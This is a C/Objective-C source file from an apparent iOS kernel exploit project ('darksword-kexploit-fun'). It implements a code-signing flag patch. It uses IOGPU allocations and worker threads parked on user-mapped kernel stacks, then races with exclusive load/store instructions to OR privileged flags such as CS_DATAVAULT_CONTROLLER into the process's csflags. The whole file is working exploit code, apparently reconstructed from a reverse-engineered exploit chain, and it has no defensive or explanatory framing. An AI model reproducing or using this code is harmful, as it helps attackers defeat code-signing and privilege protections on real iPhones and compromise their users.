//
//  csflags.m
//  darksword-kexploit-fun
//
//  Created by seo on 12/4/26.
//

#include "csflags.h"
#include "ucred.h"
#include "kstack.h"
#include "IOGPU.h"
#include "aarch64_exclusive.h"
#include "../kexploit/krw.h"

extern int csops(pid_t pid, unsigned int ops, void *useraddr, size_t usersize);

extern struct WeirdTrickContext gWeirdTrickContext;
struct kstack_spin_csflags_ctx gKstackSpinCsflagsCtx;

// ref: permissions::RO2RestrictedUcredPatcher::WeirdCsTrick @ 0x5A8708
uint32_t get_csflags(void)
{
    uint32_t csflags = 0;
    pid_t our_pid = gKstackSpinCsflagsCtx.our_pid;
    csops(our_pid ? our_pid : getpid(), CS_OPS_STATUS, &csflags, sizeof(csflags));
    return csflags;
}

// ref: std::function_void::RO2_WeirdCsTrick_lambda2::operator_call @ 0x5A9AF4
void kstack_spin_set_csflags(void *ctx)
{
    struct kstack_spin_csflags_ctx *c = (struct kstack_spin_csflags_ctx *)ctx;
    
    if (c->csflags_modified) {
        usleep(2000);
        return;
    }
    
    uint32_t csflags = c->csflags_value;
    csops(c->our_pid, CS_OPS_SET_STATUS, &csflags, sizeof(csflags));
}

// ref: permissions::RO2RestrictedUcredPatcher::WeirdCsTrick @ 0x5A87F4
#define KSTACK_CSFLAGS_SCAN_HI   4032      /* 0x3F00 bytes */ //??? /* stack_uaddr + 0x3F00 */
#define KSTACK_CSFLAGS_SCAN_LO   0xE80     /* 0x3A00 bytes */ //??? /* stack_uaddr + 0x3A00 */
int kstack_csflags_race_stack(void *stack_uaddr, size_t span, uint32_t current_csflags, uint32_t flags, int rounds)
{
    if (!stack_uaddr || span < (KSTACK_CSFLAGS_SCAN_HI + 1) * sizeof(uint32_t)) {
        return -1;
    }
    uint32_t *page = (uint32_t *)stack_uaddr;
    uint32_t cur   = current_csflags;

    for (int relocate = 0; relocate < 8; relocate++) {
        int hit = -1;
        for (int w = KSTACK_CSFLAGS_SCAN_HI; w > KSTACK_CSFLAGS_SCAN_LO; w--) {
            if (page[w] == cur) {
                hit = w;
                break;
            }
        }
        if (hit < 0) {
            continue;
        }

        uint32_t *p = &page[hit];
        for (int i = 0; i < rounds; i++) {
            uint32_t observed = ldxr32(p);
            if (observed != cur) {
                clrex();
                continue;
            }
            if (stxr32(cur | flags, p) != 0) {
                continue;
            }

            uint32_t now = get_csflags();
            if ((now & flags) == flags) {
                return 0;
            }
            if (now != cur) {
                cur = now;
                gKstackSpinCsflagsCtx.csflags_value = now | CS_DATAVAULT_CONTROLLER;
                break;
            }
        }
    }
    return (get_csflags() & flags) == flags ? 0 : -1;
}


// ref: permissions::RO2RestrictedUcredPatcher::WeirdCsTrick @ 0x5A86C0
int patch_csflags(uint32_t flags) {
    gKstackSpinCsflagsCtx.our_pid = getpid();
    gKstackSpinCsflagsCtx.csflags_modified = false;

    uint32_t current_csflags = get_csflags();
    gKstackSpinCsflagsCtx.csflags_value = current_csflags | CS_DATAVAULT_CONTROLLER;

    printf("[%s:%d] pid: %d, csflags: 0x%x, want |= 0x%x\n", __FUNCTION__, __LINE__, gKstackSpinCsflagsCtx.our_pid, current_csflags, flags);

    int r = kmem_alloc_data_via_iogpu_nq();
    printf("[%s:%d] kmem_alloc_data_via_iogpu_nq ret: %d\n", __FUNCTION__, __LINE__, r);

    r = kstack_seed_stack_freelist();
    printf("[%s:%d] kstack_seed_stack_freelist ret: %d\n", __FUNCTION__, __LINE__, r);

    r = kstack_park_workers();
    printf("[%s:%d] kstack_park_workers ret: %d\n", __FUNCTION__, __LINE__, r);

    uint32_t mapped_stack_count = kstack_find_workers_on_our_stacks();
    printf("[%s:%d] mapped_stack_count: %u, workers are parked on seeded kernel stacks\n", __FUNCTION__, __LINE__, mapped_stack_count);

    // find candidates
    uint32_t *candidates_idx = calloc(gWeirdTrickContext.worker_count, sizeof(uint32_t));
    uint32_t  candidate_cnt = 0;
    for (uint32_t i = 0; i < gWeirdTrickContext.worker_count; i++) {
        if (gWeirdTrickContext.workers[i].stack_uaddr) {
            candidates_idx[candidate_cnt++] = i;
        }
    }

    //
    int race_rc = -1;
    for (uint32_t i = 0; i < candidate_cnt && race_rc != 0; i++) {
        uint32_t candidate_idx = candidates_idx[i];

        if (kstack_release_worker(candidate_idx, kstack_spin_set_csflags, &gKstackSpinCsflagsCtx) != 0)  continue;
        usleep(50000);

        race_rc = kstack_csflags_race_stack(gWeirdTrickContext.workers[candidate_idx].stack_uaddr, 0x4000, current_csflags, flags, 0x10000);

        if (race_rc != 0) {
            kstack_stop_worker(candidate_idx);
        }
    }
    free(candidates_idx);

    if (race_rc == 0)   gKstackSpinCsflagsCtx.csflags_modified = true;

    //
    r = kstack_unpark_workers();
    printf("[%s:%d] kstack_unpark_workers ret: %d\n", __FUNCTION__, __LINE__, r);

    //
    r = kmem_alloc_data_via_iogpu_nq_restore();
    printf("[%s:%d] kmem_alloc_data_via_iogpu_nq_restore ret: %d\n", __FUNCTION__, __LINE__, r);

    return race_rc;
}
